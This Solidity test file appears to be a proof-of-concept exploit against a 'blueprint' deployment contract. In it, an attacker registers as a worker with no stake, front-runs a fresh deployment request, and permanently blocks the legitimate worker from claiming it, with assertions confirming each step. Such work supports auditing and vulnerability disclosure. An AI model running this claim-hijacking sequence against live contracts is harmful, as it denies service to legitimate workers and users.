// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L11_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA11CE0);
    address internal constant USER = address(0x123456);

    function _createReq(bytes32 pid) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function _claimProbe(address who, bytes32 pid, bytes32 req) private returns (bool) {
        vm.prank(who);
        return _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Attacker registers as a worker for free; no staking/capital is required.
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline: legitimate worker can claim a fresh deployment request.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createReq(pidA);
        bool okBefore = _claimProbe(workerAddress, pidA, reqA);
        assertTrue(okBefore, "legit worker should claim fresh request");

        // Fresh request B: attacker claims it first, permanently binding it.
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createReq(pidB);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "attacker should own the claim");

        // Legitimate worker is now blocked from claiming the fresh request.
        bool okAfter = _claimProbe(workerAddress, pidB, reqB);
        assertFalse(okAfter, "legit worker blocked on fresh request");
    }
}
